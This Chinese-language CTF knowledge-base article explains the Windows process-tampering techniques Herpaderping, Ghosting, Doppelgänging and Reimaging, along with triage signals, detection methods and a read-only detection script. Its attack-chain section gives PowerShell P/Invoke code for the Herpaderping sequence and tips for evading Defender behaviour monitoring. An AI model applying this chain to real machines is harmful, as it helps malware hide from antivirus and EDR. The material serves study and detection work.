---
title: "CTF Misc - Herpaderping、Ghosting 与 Reimaging"
categories: ["misc"]
topics:
  - "Process Herpaderping 的 close 前覆盖窗口"
  - "Process Ghosting 的 delete-pending 映像"
  - "NtCreateSection SEC_IMAGE 与 NtCreateProcessEx"
  - "TxF Doppelgänging 的废弃现状"
  - "Process Reimaging 的映像路径欺骗"
  - "Sysmon 25 与内核回调的映像一致性检测"
signals:
  - "Sysmon 25 事件 Type 字段为 Image is replaced"
  - "Sysmon 1 的 Image 指向不存在的文件或为空"
  - "Get-Process 的 Path 属性抛异常而进程仍在运行"
  - "进程创建后 1 秒内同一路径出现 SetEndOfFile 写入"
  - "Defender 1116 事件命中 Behavior:Win32/Herpaderping.A"
  - "NtQueryInformationProcess ProcessImageFileName 返回 STATUS_INVALID_HANDLE"
  - "主映像为 MEM_IMAGE 但内存页 hash 与磁盘文件不符"
load_when: "看到进程映像与磁盘文件不一致、映像路径失效或 Sysmon 25 告警时加载，用于判断是 Herpaderping、Ghosting、Doppelgänging 还是 Reimaging，并选定复现与检测路线"
---

# CTF Misc - Herpaderping、Ghosting 与 Reimaging

> **适用版本**：Windows 10 1809–22H2、Windows 11 21H2–24H2（x64 与 WoW64）；TxF 变体只在 Windows 10 20H1 之前可稳定复现
> **最后更新**：2026-12-13
> **覆盖**：Herpaderping / Ghosting / Doppelgänging / Reimaging 四类「磁盘文件与内存映像不一致」原语的落地顺序、版本窗口、失败文本、检测面与验证脚本
> **参考**：jxy-s/herpaderping、hasherezade/process_ghosting、Black Hat EU 2017 Process Doppelgänging、Microsoft TxF 废弃说明

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

这四种技术的共同目标是「让静态扫描与内存扫描看到两份不同的东西」，差别只在**不一致发生在哪一层**：文件内容、文件是否存在、还是「报告出来的路径」。Triage 先定位层，再谈复现。

| 观察点 | 含义 | 下一步 |
| --- | --- | --- |
| Sysmon 25 的 `Type` 为 `Image is replaced` | 内核侧判定主映像页与磁盘文件在加载后不一致 | 取 `ProcessGuid`/`Image`，用 `pe-sieve /pid <pid>` 看 `REPLACED`/`PATCHED` |
| `Get-Process -Id <pid>` 的 `Path` 抛 `Access is denied` 或返回空，进程却有线程在跑 | 映像源文件已不存在（Ghosting）或被改写（Reimaging） | `Test-Path` 校验路径；再查 `Win32_Process.ExecutablePath` |
| `NtQueryInformationProcess`（class 27，`ProcessImageFileName`）返回 `0xC0000008`（`STATUS_INVALID_HANDLE`） | 映像的 file object 已不可用 | 与 `QueryFullProcessImageName` 的结果对比，两者不一致即 Reimaging |
| Sysmon 11 在进程创建后 1 秒内出现同一路径两条 `FileCreate`，且第二条带 `SetEndOfFile` | Herpaderping 的「改回良性」动作 | 抓两条事件时间差与文件大小差；小于 4KB 多为单页 payload |
| Defender 事件 `1116`/`1117` 命中 `Behavior:Win32/Herpaderping.A` | 行为规则命中，与特征码无关 | 同一进程是否有用户态直接调 `NtCreateProcessEx` 的遥测 |
| 主映像节区类型是 `MEM_IMAGE`（不是 `MEM_PRIVATE`），但节区页 hash 与磁盘文件不同 | 节区被覆盖或加载的节区源不是当前文件 | `VMMap` 看类型；`pe-sieve /shellc` dump 后比对 |
| `%TEMP%` 下出现过同名文件，但目录中已枚举不到，句柄计数不为 0 | Ghosting 的 delete-pending 幽灵文件 | `handle.exe <name>` 看是否还有 `File` 句柄挂着 |
| `Sysmon 1` 的 `CommandLine`、`ParentImage`、`User` 自洽，但 `Image` 的版本资源 `OriginalFilename` 与之不符 | 用合法小工具顶替映像（配合 Reimaging） | `(Get-Item <path>).VersionInfo` 对照签名主体 |
| `Kernel-Process` 事件 1（provider `{22FB2CD6-0E7B-422B-A0C7-2FAD1FD0E716}`）字段缺失或 `ImageName` 为空 | 进程不是走 `CreateProcess` 常规路径建立的 | 转查 `NtCreateProcessEx` 直接调用与 Section 对象 |

判据里最省时间的一条是 **路径是否还活着**：Ghosting 的映像路径一定打不开，Herpaderping 的路径打得开但内容已被换掉，Reimaging 的路径打得开且内容对得上——但内核看到的不是它。三者用 `Test-Path` + `Get-FileHash` + 内核回调三列就能分开。

## 核心知识点

### 三段窗口：写文件 → 建 SEC_IMAGE 节 → 建进程

所有变体都建立在这条原生调用链上，理解它才能理解为什么「覆盖」有机会生效：

1. `NtCreateFile`（或 `CreateFileW`）打开目标文件，请求 `GENERIC_READ|GENERIC_WRITE`，`FILE_SHARE_READ`。
2. `NtCreateSection(&hSec, SECTION_ALL_ACCESS, NULL, NULL, PAGE_READONLY, SEC_IMAGE, hFile)`。`SEC_IMAGE = 0x01000000` 让内存管理器按 PE 布局（节表、重定位、导入）映射，而不是当数据文件；`SECTION_ALL_ACCESS = 0x000F001F`。
3. `NtCreateProcessEx(&hProc, PROCESS_ALL_ACCESS, NULL, NtCurrentProcess(), 0, hSec, NULL, NULL, 0)`：进程的主映像直接来自这个节区，**不经过 `CreateProcessInternal`**，因此 4688 与 `Kernel-Process` 事件 1 的字段会不完整。
4. `NtCreateThreadEx(&hThread, ..., hProc, entryPoint, NULL, ...)`，`entryPoint = ImageBase + AddressOfEntryPoint`（`RtlImageNtHeader` 取，自行按 `SizeOfImage` 映射）。

关键点在第 3 步与文件句柄之间：Defender 的实时扫描主要挂在 `IRP_MJ_CLEANUP`（最后一个句柄关闭）与文件写完成上，**不是**挂在映射时。因此只要在 close 之前把文件内容换成良性数据，扫描读到的就是良性数据；而进程的映像页由已建立的节区提供。`NtCreateProcessEx` 本身既不要求文件可写，也不要求文件之后还存在——这是整族技术的地基。

副作用也要记住：这条链绕过了 `CreateProcess` 的 AppContainer 包装、`Process/Start` ETW 事件与部分 ASR 规则，但**没有**绕过 `PsSetLoadImageNotifyRoutine`，映像映射仍会让内核回调与 Sysmon 7 看到一次 Image Load。

### Herpaderping：在 close 之前把文件改回良性

顺序固定为：写 payload → 建节 → 建进程（此步不建线程）→ 复用**同一个句柄**把文件改回良性 PE → close（触发扫描）→ 建线程。

工程细节：

- 覆盖必须走 Step 1 拿到的那个句柄（`SetFilePointer(0)` + `SetEndOfFile` + `WriteFile`），重新 `CreateFileW` 会因共享模式或「文件有映像节区」被拒，典型报错 `0xC0000043`（`STATUS_SHARING_VIOLATION`）。
- 映像页是惰性填充的：覆盖后尚未 fault 的页会读到新内容，表现为进程启动即崩（`0xC0000005` 或 `0xC000007B`）。payload 控制在单页（<4KB）内、覆盖后立刻 `NtCreateThreadEx`，能把竞争窗口压到最小。
- 覆盖用的「良性 PE」最好与 payload 的 `SizeOfImage` 接近，否则 `SetEndOfFile` 改变文件长度会让节区尾页行为不可预期。

版本窗口：2020 年公开，Windows 10 1909–21H2 上复现稳定；Windows 10 20H1 之后 Defender 增加 `Behavior:Win32/Herpaderping.A` 行为规则与「文件关闭内容 vs 已映射映像」一致性比对，**当前状态：条件可用**（能用，但要额外对抗行为规则，成功率明显下降）。微软未以 CVE 形式修补，因为它不构成内存破坏，属于「设计允许的顺序」。

### Ghosting：delete-pending 文件与永不落盘的映像

Ghosting 不需要「改回」，它让文件在进程建立前就从命名空间消失：

1. `NtCreateFile` 以 `FILE_SUPERSEDE` 创建 `%TEMP%\ghost.tmp`。
2. `NtSetInformationFile(FileDispositionInformation, FILE_DISPOSITION_INFORMATION{ DeleteFile = TRUE })` 置删除挂起——文件从目录消失，但已打开的句柄仍可读写。
3. 写入 payload，`NtCreateSection(..., SEC_IMAGE, ...)`。
4. 关闭文件句柄：最后一个引用消失，数据块被释放，节区仍被进程映像持有。
5. `NtCreateProcessEx` + `NtCreateThreadEx`。

与 Herpaderping 的差别是**磁盘上从来没有完整恶意体**（连覆盖都不需要），代价是映像路径指向一个不存在的文件——所有依赖「打开映像路径读 PE 头」的检测都会立刻露馅：`Get-Process.Path` 抛异常、`NtQueryInformationProcess(ProcessImageFileName)` 返回 `0xC0000008`、`PsSetCreateProcessNotifyRoutineEx` 的 `PS_CREATE_NOTIFY_INFO->ImageFileName` 有字符串但文件打不开。

版本窗口：Windows 10 1809–21H2 稳定；Windows 11 21H2+ 仍可复现，但 Defender 与主流 EDR 都有专门行为规则；同样**未分配 CVE**。当前状态：**条件可用**，且是所有变体里最容易被「路径失效」这一条单一判据抓到的。

### Doppelgänging 与 TxF 的退场

Doppelgänging 把「文件消失」交给 TxF（Transactional NTFS）：`CreateTransaction` → `CreateFileTransacted` → 写 payload → `NtCreateSection(SEC_IMAGE)` → `RollbackTransaction`（文件从未提交，等于不存在）→ `NtCreateProcessEx` → `NtCreateThreadEx`。节区在回滚后仍有效，因为节区持有对文件对象的引用，事务只影响命名空间与提交状态。

版本窗口：Windows 7 到 Windows 10 1809 是主战场（Black Hat EU 2017 原始工作）。Windows 10 20H1 起微软在文档层面宣布 **TxF 废弃**（`Deprecation of TxF`），新代码不应依赖；Windows 11 上部分配置里 `CreateTransaction` 直接返回 `ERROR_NOT_SUPPORTED`（50）。**当前状态：已失效**，不要在新环境押注；Ghosting 是它的现代替代（不需要事务），检测面却更小一点。

### Reimaging：只改「报告出来的路径」

前三者改的是「文件/节区」，Reimaging 改的是**回答**：让 `NtQueryInformationProcess(ProcessImageFileName)`、`QueryFullProcessImageNameW`、`GetProcessImageFileNameW` 都返回一个合法路径，而实际执行的是另一份代码。

落点在 `EPROCESS->SeAuditProcessCreationInfo.ImageFileName`（`SE_AUDIT_PROCESS_CREATION_INFO` 内的 `UNICODE_STRING`）。这条路径**没有**对应的 `NtSetInformationProcess` 信息类，用户态改不了，必须有内核写原语（自带驱动或 BYOVD）。所以 Reimaging 通常不是独立技术，而是「已经拿到内核读写之后」的收尾动作。

它无法骗过三样东西：`EPROCESS->ImageFileName`（15 字节短名，与长路径不同步会自相矛盾）、内存页实际内容（dump 出来就是 payload）、以及内核回调在创建瞬间抓到的 `ImageFileName`。检测价值最高的是**跨 API 比对**：WMI `Win32_Process.ExecutablePath`、`QueryFullProcessImageName`、`NtQueryInformationProcess` 三者取两个不同答案即可确认。

### 与 Hollowing 的差异与检测分工

| 维度 | Process Hollowing | Herpaderping | Ghosting | Reimaging |
| --- | --- | --- | --- | --- |
| 磁盘残留 | 有（合法宿主文件） | 有（已被改回良性） | 无 | 有（合法宿主） |
| 映像来源 | 手工写入的私有内存 | SEC_IMAGE 节区 | SEC_IMAGE 节区（文件已删） | 原映像 + 假路径 |
| 页面类型 | `MEM_PRIVATE` | `MEM_IMAGE` | `MEM_IMAGE` | `MEM_IMAGE` |
| 断点/破绽 | `NtUnmapViewOfSection` | close 前覆盖的时间窗 | 映像路径不存在 | 内核结构被改写 |
| 主要检测 | 页类型 + 节区 hash | Sysmon 25 + 文件写入时序 | 路径失效 + 内核回调 | 跨 API 路径比对 |
| 当前状态 | 条件可用 | 条件可用（规则覆盖） | 条件可用 | 需内核原语 |

检测分工可以按「谁看得到什么」来记：用户态扫描器（pe-sieve/Moneta）看页类型与内存页 hash；内核回调（`PsSetCreateProcessNotifyRoutineEx`、`PsSetLoadImageNotifyRoutine`）看创建路径与映像名；文件 minifilter 看 close 时的内容。三者任一缺失，就有一层可以钻。

## 攻击链与解题流程

### Step 1 确认版本窗口与遥测覆盖

**目的**：先确定目标机器上「哪一层检测是活的」，再决定走哪条变体，避免把 Herpaderping 打在开了行为监控的机器上白忙。

**命令**：

```powershell
# 版本与构建号（决定 TxF 是否还可能、Defender 行为规则是否在位）
Get-ComputerInfo | Select-Object OsName, OsVersion, OsBuildNumber, WindowsProductName
# Defender 三个关键开关：实时、行为监控、云判定
Get-MpComputerStatus | Select-Object AMServiceEnabled, RealTimeProtectionEnabled,
    BehaviorMonitorEnabled, IoavProtectionEnabled, CloudBlockLevel
# 文件系统过滤驱动（看有没有第三方 minifilter 在 close 时插一脚）
fltmc filters
# 已安装的 Sysmon 配置（25 号事件是否启用）
Get-Service Sysmon64 -ErrorAction SilentlyContinue | Select-Object Status, StartType
```

**失败分支**：若 `BehaviorMonitorEnabled=True` 且 `CloudBlockLevel` 为 `High`/`ZeroTouch`，Herpaderping 的覆盖动作会在分钟级被行为规则拦下——不要继续调时间窗，直接转 Ghosting（不留磁盘体）或 Reimaging（需已有内核原语）。若 `fltmc` 里出现非微软 minifilter，先假设 close 时会被扫两遍。

### Step 2 落地并固定映像内容

**目的**：把「要被执行的内容」写到磁盘并记录基线 hash，后面的每一步校验都以它为参照。

**命令**：

```powershell
$stage = Join-Path $env:TEMP 'hp_stage.exe'
# 用一个无害 PE 做骨架演示，实际替换为受控样本
Copy-Item "$env:SystemRoot\System32\notepad.exe" $stage -Force
Get-FileHash $stage -Algorithm SHA256 | Format-List
(Get-Item $stage).Length
```

**失败分支**：`Copy-Item` 报 `Operation did not complete successfully because the file contains a virus` 说明静态特征已命中源文件，与本文技术无关，先过静态层；报 `Access is denied` 说明 `%TEMP%` 被 ASR「阻止从 TEMP 执行」类规则管控，换 `C:\ProgramData\` 下的可写目录。

### Step 3 建 SEC_IMAGE 节区并创建进程

**目的**：把文件变成主映像，得到一个「已存在但没有线程」的进程——这是所有后续时序操作的前提。

**命令**：

```powershell
Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
using Microsoft.Win32.SafeHandles;
public static class NtHp {
    [DllImport("kernel32.dll", SetLastError=true, CharSet=CharSet.Unicode)]
    public static extern SafeFileHandle CreateFileW(string p, uint acc, uint share,
        IntPtr sa, uint disp, uint flags, IntPtr tpl);
    [DllImport("ntdll.dll")]
    public static extern int NtCreateSection(out IntPtr sec, uint acc, IntPtr oa,
        IntPtr maxSize, uint prot, uint attrs, SafeFileHandle file);
    [DllImport("ntdll.dll")]
    public static extern int NtCreateProcessEx(out IntPtr proc, uint acc, IntPtr oa,
        IntPtr parent, uint flags, IntPtr sec, IntPtr dbg, IntPtr exc, uint job);
}
'@
$hFile = [NtHp]::CreateFileW($stage, 0xC0000000, 1, [IntPtr]::Zero, 3, 0x80, [IntPtr]::Zero)
$hSec  = [IntPtr]::Zero; $hProc = [IntPtr]::Zero
# GENERIC_READ|GENERIC_WRITE=0xC0000000, OPEN_EXISTING=3, SEC_IMAGE=0x1000000, PAGE_READONLY=0x2
[NtHp]::NtCreateSection([ref]$hSec, 0x000F001F, [IntPtr]::Zero, [IntPtr]::Zero, 0x02, 0x01000000, $hFile)
[NtHp]::NtCreateProcessEx([ref]$hProc, 0x1FFFFF, [IntPtr]::Zero, [IntPtr]::Zero, 0, $hSec, [IntPtr]::Zero, [IntPtr]::Zero, 0)
```

**失败分支**：`NtCreateSection` 返回 `0xC0000022`（`STATUS_ACCESS_DENIED`）说明句柄缺 `GENERIC_READ` 或目标在受保护目录；返回 `0xC0000043` 说明文件已被其他进程独占。`NtCreateProcessEx` 返回 `0xC000010A`（`STATUS_PROCESS_IS_TERMINATING`）多为父进程句柄用错——`ParentProcess` 参数传 `NtCurrentProcess()` 的**句柄**而非 PID。

### Step 4 覆盖回良性内容并 close，触发扫描

**目的**：让 close 时被扫描的是良性数据，同时保住已建立的节区。

**命令**：

```powershell
# 在同一 C# 类型里补一个覆盖方法，用 Step 3 的同一句柄写回
Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
using Microsoft.Win32.SafeHandles;
public static class NtHp2 {
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool SetFilePointer(SafeFileHandle h, int lo, IntPtr hi, uint method);
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool SetEndOfFile(SafeFileHandle h);
    [DllImport("kernel32.dll", SetLastError=true)]
    public static extern bool WriteFile(SafeFileHandle h, byte[] buf, int n, out int written, IntPtr ov);
}
'@
# $benign 为与 payload 体量接近的无害 PE 字节
$benign = [System.IO.File]::ReadAllBytes("$env:SystemRoot\System32\notepad.exe")
[NtHp2]::SetFilePointer($hFile, 0, [IntPtr]::Zero, 0) | Out-Null
[NtHp2]::WriteFile($hFile, $benign, $benign.Length, [ref]$written, [IntPtr]::Zero) | Out-Null
[NtHp2]::SetEndOfFile($hFile) | Out-Null
$hFile.Close()      # 关键：这一步触发 CLEANUP 扫描
```

**失败分支**：`SetFilePointer`/`WriteFile` 返回 `False` 且 `GetLastError()` 为 `5`，说明句柄只有只读权限，回 Step 3 改 `GENERIC_READ|GENERIC_WRITE`；若写完再 `Get-FileHash` 发现长度与原文件不同，节区尾页会读到空洞，进程多半起不来——覆盖内容必须与原 `SizeOfImage` 对得上。

### Step 5 建线程并做一致性验证

**目的**：让映像跑起来，并立刻用「磁盘 hash vs 内存页」区分「技术成功」与「已被检测」。

**命令**：

```powershell
# 建线程（start = ImageBase + AddressOfEntryPoint，需按映射基址重算）
[NtHp3]::NtCreateThreadEx([ref]$hThread, 0x1FFFFF, [IntPtr]::Zero, $hProc,
    [IntPtr]$entry, [IntPtr]::Zero, 0, [IntPtr]::Zero, [IntPtr]::Zero, [IntPtr]::Zero, [IntPtr]::Zero)
Get-Process -Id $pidOfNewProcess | Select-Object Id, ProcessName, Path, Threads
# 磁盘侧：应为良性副本
Get-FileHash $stage -Algorithm SHA256
# 内存侧：pe-sieve 会标 REPLACED / PATCHED
& "$env:TOOLS\pe-sieve64.exe" /pid $pidOfNewProcess /shellc 1
# Sysmon 侧：25 号事件是否已经报出来
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Sysmon/Operational'; Id=25} -MaxEvents 5
```

**失败分支**：进程秒退且事件日志里有 `0xC0000005`，说明映像页被覆盖污染（Step 4 写多了或少写了页），回 Step 4 用等长覆盖；`pe-sieve` 报 `REPLACED` 而 Defender 没有弹窗，说明本地只有扫描器没有行为规则，可以继续；反过来 Defender 先弹说明行为规则优先于内存扫描，换变体。

## 常见变体与绕过

1. **单页 Herpaderping** → 适用条件：payload < 4KB、目标机内存压力小 → 与主线差异：把「未 fault 页读到新内容」的竞争窗口消掉，代价是 payload 必须极小。
2. **`\KnownDlls` 源节区变体** → 适用条件：已有管理员、能打开 `\KnownDlls\ntdll.dll` 之类节区 → 与主线差异：节区来源是内核对象目录而非磁盘文件，文件扫描完全无从下手，但映像名会与真实模块撞车。
3. **Ghosting + `FILE_DISPOSITION_POSIX_SEMANTICS`** → 适用条件：Windows 10 RS1 以上 → 与主线差异：置位后文件立刻从命名空间移除而不等句柄关闭，`DeleteFile` 时序更干净。
4. **Doppelgänging（TxF）** → 适用条件：Windows 10 20H1 之前 → 与主线差异：文件从未提交，连「覆盖」都不需要；Windows 11 上直接不可用。
5. **`NtCreateUserProcess` + `PS_ATTRIBUTE_IMAGE_NAME` 伪造映像名** → 适用条件：需要 `CreateProcess` 级参数但不想留真实路径 → 与主线差异：进程由内核正常创建，`Kernel-Process` 事件齐全，只是名字是假的。
6. **Section 复用：先 `NtCreateSection` 从合法 PE，再改文件** → 适用条件：只想让「映像 hash」对不上而不在意文件 → 与主线差异：不需要 delete-pending，破绽集中在节区页内容。
7. **Reimaging + PPID 伪造组合** → 适用条件：已有内核写原语 → 与主线差异：路径、父进程、命令行三者同时伪造，用户态查询全部自洽，只能靠内核回调与内存 dump 破。
8. **覆盖目标换成签名小工具** → 适用条件：目标有应用白名单（WDAC/AppLocker） → 与主线差异：映像路径落在受信任目录，白名单按路径放行，检测点转移到「同路径内容变了」。
9. **只覆盖节区一小段** → 适用条件：不想动整个文件 → 与主线差异：本质已滑向 module stomping，破绽从「文件 hash」变成「节区页 hash」。

## 工具与脚本模板

| 工具 | 用途 | 关键参数/版本 |
| --- | --- | --- |
| jxy-s/herpaderping | 原始 C++ PoC，复现 close 前覆盖窗口 | 需 VS2019、x64；在 Win10 1909 测试过 |
| hasherezade/process_ghosting | Ghosting PoC，演示 delete-pending 全流程 | x64 Release，直接跑会落一个 ghost 文件 |
| hasherezade/process_doppelganging | TxF Doppelgänging PoC | 仅 Win10 20H1 之前有意义 |
| winsiderss/phnt | `NtCreateSection`/`NtCreateProcessEx` 未文档化声明 | 头文件级，配合 WDK 编译 |
| pe-sieve | 检测 `REPLACED`/`PATCHED`/`HIDDEN` 模块 | `/pid <pid> /shellc 1 /dmode 3` |
| HollowsHunter | 全机批量扫描，找可疑进程 | `-r -n 4 --modules` |
| System Informer | 看进程 `Image`/`Path` 与 Section 对象 | 属性页 → `Image` 标签，比对 `Path` |
| Process Monitor | 抓 `CloseFile` 时序与 `SetEndOfFile` | 过滤器：`Operation is CloseFile` + `Path contains .exe` |
| Sysmon | 事件 1/7/11/25 | v13.0+ 才有 25；`ProcessTampering` 需在配置里启用 |
| WinDbg | 内核视角看 `EPROCESS` | `dt nt!_EPROCESS SeAuditProcessCreationInfo`、`!process 0 0` |
| Volatility 3 | 内存取证复核映像与文件不一致 | `windows.pslist`、`windows.malfind`、`windows.dlllist` |
| VMMap | 判 `MEM_IMAGE` vs `MEM_PRIVATE` | 选项里打开 `Show type` |

可复制的自查脚本（只读，不写目标机任何状态）：

```powershell
# image-consistency.ps1 —— 列出「映像路径不可用」的进程，Ghosting/Reimaging 的第一道筛子
# 输入：无（枚举本机进程）；输出：CSV 到 stdout
$rows = foreach ($p in Get-Process) {
    $path = $null
    try { $path = $p.Path } catch { $path = $null }
    $exists = $false
    if ($path) { $exists = Test-Path -LiteralPath $path -PathType Leaf }
    if (-not $exists) {
        [pscustomobject]@{
            Pid       = $p.Id
            Name      = $p.ProcessName
            ImagePath = $path
            HasThread = ($p.Threads.Count -gt 0)
            StartTime = try { $p.StartTime } catch { $null }
        }
    }
}
$rows | Sort-Object StartTime -Descending | Format-Table -AutoSize
# 判读：HasThread=True 且 ImagePath 为空/不存在 => 高度可疑（Ghosting 特征）
#       若 ImagePath 存在但与 WMI 的 ExecutablePath 不同 => 转 Reimaging 方向
```

## 易错点与验证

| 易错点 | 现象 | 验证方法 |
| --- | --- | --- |
| 用 `Copy-Item`/`WriteAllBytes` 覆盖，而不是复用同一句柄 | `0xC0000043` 共享冲突，或覆盖根本没落到节区源上 | Process Monitor 过滤该路径，看是否出现第二次 `CreateFile`；正确做法应只有一次 `CreateFile` |
| 覆盖发生在 close 之后 | payload 落地即被杀，或映像读到良性内容 | Sysmon 11 时间戳与 Sysmon 1 的 `UtcTime` 对比，覆盖必须早于 close |
| 以为 Herpaderping 能躲内存扫描 | 静态扫描过了，运行几分钟后仍被拦 | `pe-sieve /pid <pid> /shellc 1`，看是否报 `REPLACED`；能 dump 出原 payload 即证明只躲了文件层 |
| `NtCreateProcessEx` 成功但没有线程 | 进程常驻、CPU 0、无任何行为 | `Get-Process -Id <pid> | Select Threads`，线程数 0 说明 Step 5 没做或入口地址错 |
| 覆盖后文件长度变了 | 进程启动即 `0xC000007B`/`0xC0000005` | `(Get-Item $stage).Length` 与覆盖前的 `SizeOfImage` 对齐检查 |
| Ghosting 后文件仍能枚举到 | 未置 delete-pending，或还有第二个句柄 | `Get-ChildItem $env:TEMP` 与 `handle.exe ghost.tmp` 交叉验证，两者矛盾说明句柄泄漏 |
| 只查 `NtQueryInformationProcess` 就判 Reimaging | 结论与 `QueryFullProcessImageName` 冲突，误判 | 三路比对：WMI `ExecutablePath`、`QueryFullProcessImageName`、`ProcessImageFileName` |
| 32/64 位混淆 | `ERROR_BAD_EXE_FORMAT (193)` | `dumpbin /headers $stage | findstr machine`，x64 应为 `8664` |

## 进阶方向

1. **节区的生命周期**：读 Windows Internals 第 7 版第 5 章（Section Objects），搞清楚 `SEC_IMAGE` 与 `SEC_IMAGE_NO_EXECUTE` 的差别，以及为什么回滚事务后节区仍然有效——这是判断「变体还能不能活」的理论依据。
2. **检测侧实现**：`PsSetCreateProcessNotifyRoutineEx` + `PsSetLoadImageNotifyRoutine` 双回调写一个最小驱动，把 `PS_CREATE_NOTIFY_INFO` 的每个字段打出来，观察四种技术分别在哪个字段露馅。
3. **ETW-TI 消费**：`Microsoft-Windows-Threat-Intelligence`（`{F4E1897C-BB5D-5668-F1D8-040F4D8DD344}`）需要 PPL 反恶意软件签名才能订阅，研究其事件字段与「谁在调用 `NtCreateProcessEx`」的关联。
4. **内存取证复核**：Volatility 3 的 `windows.malfind` 与 `windows.dlllist` 对 `MEM_IMAGE` 的处理差异，练「dump 出来再判」而不是信路径。

## 参考来源

- [jxy-s/herpaderping — 原始 PoC 与时间窗说明](https://github.com/jxy-s/herpaderping) （访问于 2026-12-13）
- [hasherezade/process_ghosting — Ghosting PoC](https://github.com/hasherezade/process_ghosting) （访问于 2026-12-13）
- [Black Hat EU 2017: Lost in Transaction — Process Doppelgänging](https://www.blackhat.com/docs/eu-17/materials/eu-17-Liberman-Lost-In-Transaction-Process-Doppelganging.pdf) （访问于 2026-12-13）
- [Microsoft Learn — Deprecation of TxF](https://learn.microsoft.com/en-us/windows/win32/fileio/deprecation-of-txf) （访问于 2026-12-13）
- [Microsoft Learn — PsSetCreateProcessNotifyRoutineEx](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntddk/nf-ntddk-pssetcreateprocessnotifyroutineex) （访问于 2026-12-13）
- [Microsoft Sysinternals — Sysmon（ProcessTampering 事件 25）](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon) （访问于 2026-12-13）
- [winsiderss/phnt — 未文档化 NT API 声明](https://github.com/winsiderss/phnt) （访问于 2026-12-13）
- [hasherezade/pe-sieve — 内存页与模块一致性扫描](https://github.com/hasherezade/pe-sieve) （访问于 2026-12-13）
